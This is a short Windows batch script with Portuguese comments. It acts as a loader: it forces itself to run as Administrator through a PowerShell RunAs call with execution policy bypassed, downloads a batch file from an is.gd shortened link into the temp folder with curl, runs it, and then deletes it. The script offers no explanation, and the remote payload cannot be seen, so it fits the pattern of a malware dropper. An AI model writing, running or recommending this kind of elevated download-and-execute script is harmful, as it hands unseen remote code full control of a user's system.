@echo off
setlocal

set "URL=https://is.gd/myuxge"
set "OUT=%TEMP%\etveel_temp.bat"

:: Garante execucao como Administrador
net session >nul 2>&1
if %errorlevel% neq 0 (
    powershell -NoProfile -ExecutionPolicy Bypass -Command "Start-Process -FilePath '%~f0' -Verb RunAs"
    exit /b
)

:: Baixa o script via curl.exe
curl.exe -fsSL "%URL%" -o "%OUT%"
if %errorlevel% neq 0 (
    echo [ERRO] Falha ao baixar o arquivo de %URL%
    pause
    exit /b 1
)

:: Verifica se o arquivo nao esta vazio
for %%A in ("%OUT%") do if %%~zA equ 0 (
    echo [ERRO] O arquivo baixado esta vazio.
    del /q "%OUT%" >nul 2>&1
    pause
    exit /b 1
)

:: Executa o script baixado
cmd.exe /c "%OUT%"
set "RC=%errorlevel%"

:: Limpa o temporario ao finalizar
del /q "%OUT%" >nul 2>&1
exit /b %RC%